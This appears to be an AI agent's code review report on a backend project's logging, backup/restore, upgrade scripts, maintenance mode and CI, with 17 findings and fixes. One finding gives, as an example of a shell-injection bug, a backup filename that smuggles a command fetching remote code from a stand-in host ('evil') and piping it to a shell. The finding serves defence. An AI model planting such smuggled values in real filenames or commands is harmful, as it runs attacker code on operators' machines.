---
phase: 12-ops-observability
reviewed: 2026-12-03T19:38:00Z
depth: standard
files_reviewed: 42
files_reviewed_list:
  - .github/workflows/ci.yml
  - .gitignore
  - Dockerfile
  - docker-compose.yml
  - ci/assert-metrics.mjs
  - ci/fixtures/generate-previous-release.sh
  - ci/fixtures/generate-previous-release.ts
  - ci/fixtures/previous-release.sql
  - docs/CONFIGURATION.md
  - docs/DEPLOYMENT.md
  - packages/backend/src/app.ts
  - packages/backend/src/config/env.ts
  - packages/backend/src/controllers/admin.controller.ts
  - packages/backend/src/lib/logger.ts
  - packages/backend/src/lib/maintenance.ts
  - packages/backend/src/lib/metrics.ts
  - packages/backend/src/lib/rotating-file-stream.ts
  - packages/backend/src/routes/admin.routes.ts
  - packages/backend/src/routes/health.routes.ts
  - packages/backend/src/routes/index.ts
  - packages/backend/src/routes/metrics.routes.ts
  - packages/backend/src/services/admin.service.ts
  - packages/backend/src/services/restore.service.ts
  - packages/backend/src/tests/health.test.ts
  - packages/backend/src/tests/logger.test.ts
  - packages/backend/src/tests/maintenance.test.ts
  - packages/backend/src/tests/metrics.routes.test.ts
  - packages/backend/src/tests/metrics.test.ts
  - packages/backend/src/tests/restore-prepare.test.ts
  - packages/backend/src/tests/restore-script.test.ts
  - packages/backend/src/tests/restore.integration.test.ts
  - packages/backend/src/tests/restore.service.test.ts
  - packages/backend/src/tests/rotating-file-stream.test.ts
  - packages/backend/src/tests/upgrade-script.test.ts
  - packages/web/src/pages/admin/Backups.tsx
  - packages/web/src/pages/admin/restore-panel.ts
  - packages/web/src/pages/admin/restore-panel.test.ts
  - scripts/lib/common.sh
  - scripts/restore.sh
  - scripts/sql/restore-apply.sql
  - scripts/sql/terminate-backends.sql
  - scripts/upgrade.sh
findings:
  critical: 3
  warning: 6
  info: 8
  total: 17
  necessity: 1
status: issues_found
---

# Phase 12: Code Review Report

**Reviewed:** 2026-12-03T19:38:00Z
**Depth:** standard
**Files Reviewed:** 42
**Status:** issues_found

## Summary

The operator loop is largely well built. The maintenance guard is method-based and
mounted before body parsing and before every router, so I could not find a bypass;
`restore.sh` quotes every interpolation into `docker compose run`; the API never
executes SQL; `DATABASE_URL` is expanded only inside the container and every captured
stderr is passed through `redact`; `/api/metrics` is bounded (50 route classes, 256-sample
reservoir) and carries no ids, emails or SQL. Typecheck is clean and the eight new unit
test files pass locally (57 tests), including the script harnesses that prove ordering
and refuse to apply on validation/snapshot/confirmation failures.

The defects are in the failure paths. Three are release-blocking:

1. A single failed `renameSync` during log rotation emits an unhandled `'error'` on a
   pino multistream destination and **kills the backend process** (reproduced locally).
2. `upgrade.sh` resolves `BACKUP_DIR`/`PORT` from the *shell* environment, not `.env`,
   while Compose mounts the volume at the `.env` path and `-e BACKUP_DIR=…` overrides
   the container value. With an overridden `BACKUP_DIR`, the "verified" pre-upgrade
   backup is written to an unmounted image directory that `--rm` deletes, and the
   migration proceeds with no restorable backup.
3. The prepared restore command is built by string concatenation of an unquoted
   filename, so a backup filename containing shell metacharacters becomes operator
   shell injection when copy-pasted — the product's primary UX for this feature.

Also worth attention: CI claims to run `restore.integration` against PG17 but never
installs a PostgreSQL 17 client, so `checkRunner()` skips the whole suite and the job
stays green.

Not covered: `ci/fixtures/previous-release.sql` (726 lines of generated dump) was
inspected at head/tail/`\restrict` boundaries only; `restore.integration.test.ts` could
not be executed here (no `psql`/`pg_dump` on this host, same skip the phase summaries
report) so its assertions were reviewed statically.

## Critical Issues

### CR-01: Rotation failure crashes the process and permanently stops file logging

**File:** `packages/backend/src/lib/rotating-file-stream.ts:33-40` (also `packages/backend/src/lib/logger.ts:24-35`)
**Issue:** `_write` closes the fd, then renames. If `renameSync` throws (read-only
remount, `ENOSPC`, `EACCES`, `EXDEV`, container started with a stale `cadence.log.1`
owned by another uid) the `catch` calls `callback(err)` while `this.fd` still points at
the now-closed descriptor. Writable then emits `'error'`; pino's `multistream` never
attaches an `'error'` listener to a user-supplied stream (`node_modules/pino/lib/multistream.js:130-160`;
only `buildSafeSonicBoom` does, and that is for pino's own destination), so the event is
unhandled and Node aborts the process. Reproduced against the real module:

```
write1 cb: ok
write2 (rename should fail) cb: EACCES
STREAM error event: EACCES … rename … cadence.log -> cadence.log.1
write3 (fd is stale) cb: ERR_STREAM_DESTROYED
# without an 'error' listener: "throw er; // Unhandled 'error' event" -> exit 1
```

So the exact condition the class exists to absorb (a log write that cannot be
completed) takes the production API down, and even if it did not, every later write
fails with `EBADF`/`ERR_STREAM_DESTROYED` because the fd is never reopened. `_final`
(line 49) can also throw on an already-closed fd, leaving `stream.end()` unresolved.
The DB pool comment in `db/index.ts:16-19` shows the team already knows this class of
failure ("Without this listener … terminates the process").

**Fix:** keep the fd valid on a rotation failure and never let the stream emit an
unlistened error.

```ts
override _write(chunk: Buffer, _encoding: BufferEncoding, callback: (error?: Error | null) => void): void {
  try {
    writeSync(this.fd, chunk);
    this.size += chunk.length;
  } catch (err) {
    return callback(err as Error);
  }
  if (this.size < this.maxBytes) return callback();

  closeSync(this.fd);
  try {
    renameSync(this.filePath, `${this.filePath}.1`);
    this.fd = openSync(this.filePath, 'a', FILE_MODE);
    this.size = 0;
    return callback();
  } catch {
    // Could not rotate: keep appending to the current file. The file may grow
    // past maxBytes, but logging continues and nothing is lost.
    this.fd = openSync(this.filePath, 'a', FILE_MODE);
    this.size = statSync(this.filePath).size;
    return callback();
  }
}
```

and in `logger.ts`, after `createRotatingFileStream`, attach
`rotating.on('error', (err) => process.stdout.write(...))` as a last-resort guard, plus
a test that makes the directory read-only mid-stream (the current suite only covers
"directory missing at open", which is why this shipped).

### CR-02: `upgrade.sh` can lose the only rollback backup when `BACKUP_DIR` is set in `.env`

**File:** `scripts/upgrade.sh:18,34` (same defect in `scripts/restore.sh:13`)
**Issue:** Both scripts resolve `BACKUP_DIR="${BACKUP_DIR:-/var/backups/cadence}"` from
the *process* environment and never load `.env`, then force that value into the
one-off container with `-e BACKUP_DIR="$BACKUP_DIR"`. Compose, however, interpolates the
volume mount target from `.env` (`docker-compose.yml:36,39`), and the two are
independent: `-e` only overrides the environment variable, not the mount. `.env.example:24`
and `docs/CONFIGURATION.md:24` tell operators to set `BACKUP_DIR` in `.env`. With, say,
`BACKUP_DIR=/data/backups` in `.env` and nothing exported in the shell:

- the `cadence_backups` volume is mounted at `/data/backups`;
- `upgrade.sh` writes the pre-upgrade dump to `/var/backups/cadence` — which exists as a
  plain directory **inside the image** (`Dockerfile:51`), so `pg_dump` succeeds and the
  `test -s` check passes;
- the one-off container exits with `--rm`, taking that directory with it;
- `db:migrate:prod` then runs against the live database with **no usable backup**, and
  the script advertises a rollback path (`Pre-upgrade backup: /var/backups/cadence/…`,
  `.upgrade-state.json`) that does not exist.

The identical divergence hits the health poll: `PORT` comes from the shell
(`upgrade.sh:19`), so a `PORT` overridden in `.env` makes a successful upgrade report
exit 7 after 60 failed probes. `restore.sh` is loud rather than silent (validation in the
wrong directory returns exit 3), but the operator is then stuck with no way to apply.
**Fix:** resolve the values from Compose, not the shell. In `scripts/lib/common.sh`:

```bash
# The Compose file is the source of truth for these: they are both container
# env and volume mount targets, so a shell-only value can silently diverge.
load_compose_env() {
  if [ -f "$ROOT/.env" ]; then
    set -a; . "$ROOT/.env"; set +a
  fi
}
load_compose_env
```

(or `BACKUP_DIR="$(compose run --rm --no-deps -T --entrypoint printenv backend BACKUP_DIR)"`),
then drop the hardcoded defaults in both scripts. Add a script test with a `.env` whose
`BACKUP_DIR` differs from the default and assert the dump lands in the mounted path.

### CR-03: Backup filename is interpolated unquoted into the copy-paste command (shell injection)

**File:** `packages/backend/src/controllers/admin.controller.ts:31` (validation at `packages/backend/src/services/restore.service.ts:36-42`)
**Issue:** `command: `${RESTORE_SCRIPT} ${backup.filename}`` is the string the admin UI
shows and the operator is instructed to copy and paste into a shell
(`docs/DEPLOYMENT.md:307`, `restore-panel.ts:19`). `validateBackupForRestore` accepts any
plain basename — spaces, `;`, `$(…)`, backticks, `&`, quotes are all allowed, and
`listBackups()` will happily list a file an operator (or a compromised backup volume)
placed there. A file named `x; curl evil|sh;.sql` produces
`./scripts/restore.sh x; curl evil|sh;.sql`, which runs the injected command **before**
`restore.sh` ever validates anything — bypassing the typed-filename confirmation, which
only protects the script, not the operator's shell. This is the one place where
"the command can't drift from the docs" turns a server response into executable text.
**Fix:** shell-quote the argument (and optionally constrain the charset):

```ts
const shellQuote = (value: string): string => `'${value.replaceAll("'", `'\\''`)}'`;
...
command: `${RESTORE_SCRIPT} ${shellQuote(backup.filename)}`,
```

and in `validateBackupForRestore`, reject names outside `[A-Za-z0-9._-]` (every name
`createBackup()` produces already matches). Update `restore.service.test.ts` with a
filename containing `$(…)` and assert the returned command is quoted.

## Warnings

### WR-01: CI never proves `restore.integration` — the suite silently skips

**File:** `.github/workflows/ci.yml:74-106`
**Issue:** `migration-matrix` adds `src/tests/restore.integration.test.ts` to the run
line, but no step installs a PostgreSQL 17 client. `checkRunner()`
(`restore.integration.test.ts:126-150`) skips when `psql`/`pg_dump` is missing or older
than the server, and `ubuntu-latest` (24.04) ships client 16 against the PG17 service —
so every restore test calls `context.skip(true, …)` and the job is green. `12-04-SUMMARY.md:199`
confirms the suite has only ever been exercised manually. The comment
"restore.integration runs the exact restore SQL against the same PG17" is therefore not
enforced.
**Fix:** add
`sudo apt-get update && sudo apt-get install -y postgresql-client-17` (PGDG repo) before
the run, and assert no skip occurred:

```bash
npx vitest run src/tests/restore.integration.test.ts --reporter=json > /tmp/r.json
node -e "const r=require('/tmp/r.json'); if (r.numPendingTests) {console.error('restore.integration skipped'); process.exit(1)}"
```

### WR-02: New CI job has no `timeout-minutes`

**File:** `.github/workflows/ci.yml:233-320`
**Issue:** `upgrade-from-fixture` (and the pre-existing jobs) define no job-level
`timeout-minutes`. It runs two `docker build`s plus a boot-and-poll loop; a hung
`docker build` or an image that never reaches health occupies a runner until the
6-hour default.
**Fix:** add `timeout-minutes: 25` to `upgrade-from-fixture` (and the other jobs;
`production-image-smoke` is the next most exposed).

### WR-03: API and script disagree on which dump headers are acceptable

**File:** `packages/backend/src/services/restore.service.ts:105-107` vs `scripts/restore.sh:41`
**Issue:** The API accepts a dump whose first bytes are `\restrict ` **followed by** the
banner; `restore.sh` requires the literal `PostgreSQL database dump` within the first 64
bytes, which is impossible for that form (10 + key + 1 + 3 bytes precede the banner; a
32-char key pushes it past 64). So `POST /api/admin/restore/prepare` can return
`mode: maintenance` and a command that `restore.sh` then rejects with exit 3, leaving
writes disabled and no restore done. `restore.service.test.ts:142-147` asserts the
API-only form, encoding the divergence as intended behaviour.
**Fix:** delete the unreachable branch (see IN-01) so both layers require the banner
first and stay in lockstep; if the forward-compat is really wanted, make the shell
check accept the same alternative instead of extending only one validator.

### WR-04: A live read connection can abort the restore at the 30 s lock timeout

**File:** `scripts/restore.sh:106-122`
**Issue:** The script terminates other backends, then immediately starts the
single transaction that takes `ACCESS EXCLUSIVE` locks via `DROP SCHEMA … CASCADE`. The
backend service is still running (the post-check needs it), and every read reconnects
through the pool, taking `ACCESS SHARE`. One read inside the `terminate → DROP` window
makes `DROP SCHEMA` wait, hits `lock_timeout = 30000`, and the whole restore rolls back
with exit 6. Maintenance blocks writes but not reads, so the trigger is any authenticated
`GET` (admin UI, uptime monitor, user tab). `docs/DEPLOYMENT.md:333-336` describes this
as "reads can fail", but the observable outcome is a failed restore.
**Fix:** quiesce the backend before the apply (`compose stop backend`) and start it again
before the post-restore `curl`, or loop the terminate statement until
`pg_stat_activity` shows no other client on the database and log that it waited.

### WR-05: Maintenance mode also blocks login/refresh, so "reads keep working" expires with the access token

**File:** `packages/backend/src/lib/maintenance.ts:17-24`
**Issue:** `ALWAYS_ALLOWED` is only `/api/health` and `/api/metrics`; `POST /api/auth/refresh`
and `POST /api/auth/login` (`routes/auth.routes.ts:11-12`) are mutations by the guard's
method rule. Access tokens default to 15 minutes (`env.ts:10`). A restore prepared and
then left while the operator investigates therefore turns every authenticated read into
a 401 within 15 minutes, with no way to re-authenticate short of restarting the backend —
contradicting D-02's "reads keep working".
**Fix:** allow the two auth endpoints that only issue/rotate credentials:

```ts
const ALWAYS_ALLOWED = new Set(['/api/health', '/api/metrics', '/api/auth/login', '/api/auth/refresh']);
```

and add a case to `maintenance.test.ts` asserting a refresh POST is not 503.

### WR-06: A legitimately empty backup reports failure after the destructive apply

**File:** `scripts/restore.sh:125-131`
**Issue:** The post-check requires `SELECT count(*) FROM users > 0`. A valid dump of an
empty instance (fresh install, or a backup taken before the first registration) restores
correctly and is then reported as `exit 7 post-restore check failed: users table is empty`
— after the schema has been dropped and replayed. The operator's most likely reaction is
to re-run the restore, and the script's own contract says exit 7 means the restore did
not prove itself.
**Fix:** accept zero rows when the dump genuinely has no `users` data — e.g. compare
`count(*)` against the count in the dump (grep `COPY public.users` block) or drop the
`> 0` requirement and keep only the "query succeeded" check.

## Info

### IN-01: Unreachable branch — `\restrict`-first header form cannot occur in this stack

**File:** `packages/backend/src/services/restore.service.ts:105-107`
**Category:** necessity
**Issue:** `pg_dump` 17.6–17.12 always writes the banner before `\restrict`
(`12-RESEARCH.md:247` cites `pg_backup_archiver.c:448` then `:464`), and the committed
fixture proves it on disk — `ci/fixtures/previous-release.sql` line 5 is the `\restrict`
line, after four banner lines. No dump produced by this stack (or by the fixture) can hit
the `startsWith(RESTRICT_HEADER)` arm, and the one place that accepts it (the API) is the
one place that does not apply the dump (WR-03).
**Fix:** delete the `RESTRICT_HEADER` arm and its test; keep the banner-first requirement
in both layers.

### IN-02: CI hardcodes the migration count 5

**File:** `.github/workflows/ci.yml:283`
**Issue:** `test "$(… __drizzle_migrations)" = "5"` fails the moment a sixth migration
lands, with a message that looks like a broken upgrade rather than a stale expectation.
**Fix:** compare against the fixture's 2 + the number of migrations in the image
(`ls packages/backend/migrations/*.sql | wc -l`), or assert `> 2` plus the data-preserved
checks that already follow.

### IN-03: Documented metrics example shows 5 buckets, the endpoint emits 11

**File:** `docs/DEPLOYMENT.md:565`
**Issue:** The sample body lists `{"5":2,"10":4,"25":3,"50":1,"+Inf":0}` while the
prose below (line 579) and the code (`metrics.ts:7-8`) define 11 keys. An operator
writing a dashboard from the doc will key off a shape the server never sends.
**Fix:** show all 11 keys, or truncate with a `…` and say the full set is listed below.

### IN-04: `.env.example` omits `LOG_DIR`

**File:** `.env.example:21-24`
**Issue:** Every other operator-facing variable the phase documents is in the template,
but `LOG_DIR` is absent even though `docs/CONFIGURATION.md:24` and the Compose file
reference it. Operators following the template will never see the knob.
**Fix:** add `LOG_DIR=/var/log/cadence` next to `BACKUP_DIR`.

### IN-05: Restore exit-code table says a filename containing `.` exits 2

**File:** `docs/DEPLOYMENT.md:345`
**Issue:** "Usage error, or a filename containing `/`, `.`, or `..`" is wrong: every
backup filename contains `.sql` (`createBackup()` produces
`cadence-backup-<iso>.sql`), and `restore.sh:26-29` only rejects `''`, `.`, `..` and any
name containing `/`.
**Fix:** "Usage error, or a filename that is `.`, `..`, or contains `/`".

### IN-06: `validateBackupForRestore` only translates `ENOENT`

**File:** `packages/backend/src/services/restore.service.ts:57-66`
**Issue:** `stat` failures other than "missing" (a bind-mounted dir the container user
cannot traverse, `EACCES`, `ELOOP` from a symlink loop) escape as generic 500s from the
route, so the admin sees an unhelpful error during exactly the situation where they need
a precise one.
**Fix:** map `EACCES`/`EPERM` to `400 RESTORE_INVALID` ("backup is not readable by the
backend user") and keep the rethrow for the rest.

### IN-07: `assert-metrics.mjs` duplicates the bucket count

**File:** `ci/assert-metrics.mjs:9`
**Issue:** `BUCKET_COUNT = 11` re-declares a constant owned by `metrics.ts:7-8`. Adding a
boundary updates the code and its unit test but silently fails the booted-image check.
**Fix:** assert `Object.keys(route.buckets).length === Object.keys(route.buckets).length`
of a known reference is not possible without importing, so at minimum move the expected
key list next to `BUCKET_KEYS` or derive it by hitting the endpoint once and comparing
two route classes for identical key sets.

### IN-08: Secondary "Prepare restore" buttons stay enabled after a restore is prepared

**File:** `packages/web/src/pages/admin/Backups.tsx:309-315`
**Issue:** Once `prepared` is set, only the clicked row is disabled (`preparing === backup.filename`);
every other row still offers **Prepare restore**. Clicking one issues a second POST, gets
503 `MAINTENANCE`, and renders the amber "a restore is already prepared" banner underneath
the still-visible first command panel — two contradictory pieces of guidance for a
destructive action.
**Fix:** disable all prepare buttons when `prepared !== null` and keep the panel as the
single source of the active command; `disabled={preparing !== null || prepared !== null}`
with the existing disabled style.

---

_Reviewed: 2026-12-03T19:38:00Z_
_Reviewer: the agent (gsd-code-reviewer)_
_Depth: standard_
